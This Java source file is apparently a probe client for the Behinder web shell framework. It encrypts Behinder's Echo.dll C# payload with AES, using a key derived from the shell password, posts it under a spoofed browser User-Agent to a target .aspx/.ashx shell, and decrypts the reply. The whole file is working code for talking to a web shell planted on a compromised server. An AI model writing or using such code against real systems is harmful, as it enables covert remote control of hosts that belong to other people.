import java.io.*;
import java.net.*;
import java.security.MessageDigest;
import java.util.Base64;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import net.rebeyond.behinder.utils.Utils;

/** 探针：按官方 aspx 逻辑（Echo.dll + 尾部 token）构造请求，观察响应与日志 */
public class ProbeAshxClient {
    public static void main(String[] a) throws Exception {
        String url = a[0], pass = a[1];
        String content = a.length > 2 ? a[2] : "PINGPROBE";
        String key = md5hex(pass).substring(0, 16);
        byte[] dll = Utils.getResourceData("net/rebeyond/behinder/payload/csharp/Echo.dll");
        String token = "~~~~~~content:" + Base64.getEncoder().encodeToString(content.getBytes("UTF-8"));
        byte[] plain = Utils.mergeBytes(dll, token.getBytes("UTF-8"));
        Cipher c = Cipher.getInstance("AES/ECB/PKCS5Padding");
        c.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(key.getBytes("US-ASCII"), "AES"));
        byte[] body = Base64.getEncoder().encode(c.doFinal(plain));
        System.out.println("key=" + key + " dll=" + dll.length + " plain=" + plain.length + " body=" + body.length);

        HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setRequestProperty("Content-Type", "application/octet-stream");
        conn.setRequestProperty("User-Agent", "Mozilla/5.0");
        conn.getOutputStream().write(body);
        int code = conn.getResponseCode();
        System.out.println("HTTP " + code);
        for (String h : new String[]{"Server","Content-Type","Content-Length","Set-Cookie"})
            System.out.println("  " + h + ": " + conn.getHeaderField(h));
        InputStream is = code >= 400 ? conn.getErrorStream() : conn.getInputStream();
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        if (is != null) { int n; byte[] buf = new byte[8192]; while ((n = is.read(buf)) > 0) bo.write(buf, 0, n); }
        byte[] resp = bo.toByteArray();
        System.out.println("respLen=" + resp.length);
        System.out.println("respTxt=[" + new String(resp, "UTF-8") + "]");
        try {
            byte[] dec = decrypt(key, resp);
            System.out.println("decOK len=" + dec.length + " txt=[" + new String(dec, "UTF-8") + "]");
        } catch (Throwable t) {
            System.out.println("decERR " + t);
        }
    }
    static byte[] decrypt(String key, byte[] resp) throws Exception {
        String s = new String(resp, "UTF-8").trim();
        byte[] raw = Base64.getDecoder().decode(s);
        Cipher c = Cipher.getInstance("AES/ECB/PKCS5Padding");
        c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key.getBytes("US-ASCII"), "AES"));
        return c.doFinal(raw);
    }
    static String md5hex(String s) throws Exception {
        StringBuilder sb = new StringBuilder();
        for (byte b : MessageDigest.getInstance("MD5").digest(s.getBytes("UTF-8"))) sb.append(String.format("%02x", b));
        return sb.toString();
    }
}
